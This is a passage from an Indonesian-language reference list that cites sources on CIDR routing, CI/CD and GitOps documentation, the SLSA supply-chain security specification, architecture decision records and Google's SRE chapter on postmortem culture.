  - RFC 4632: *Perutean Antar-domain Tanpa Kelas (CIDR)* (dasar alokasi awalan IPAM)
- **CI/CD, GitOps & Keamanan Rantai Pasokan**:
  - Dokumentasi Tindakan GitHub (Alur Kerja, Ekspresi, OIDC) — [https://docs.github.com/en/actions](https://docs.github.com/en/actions)
  - Dokumentasi CI/CD GitLab — [https://docs.gitlab.com/ee/ci/](https://docs.gitlab.com/ee/ci/)
  - Prinsip OpenGitOps — [https://opengitops.dev/](https://opengitops.dev/)
  - Spesifikasi SLSA (Tingkat Rantai Pasokan untuk Artefak Perangkat Lunak) — [https://slsa.dev/](https://slsa.dev/)
- **Operasi Teknik**:
  - Catatan Keputusan Arsitektur (ADR / MADR) — [https://adr.github.io/](https://adr.github.io/)
  - Beyer, B., dkk. *Rekayasa Keandalan Situs* (Google), Bab 15: *Budaya Postmortem: Belajar dari Kegagalan* — [https://sre.google/sre-book/postmortem-culture/](https://sre.google/sre-book/postmortem-culture/)
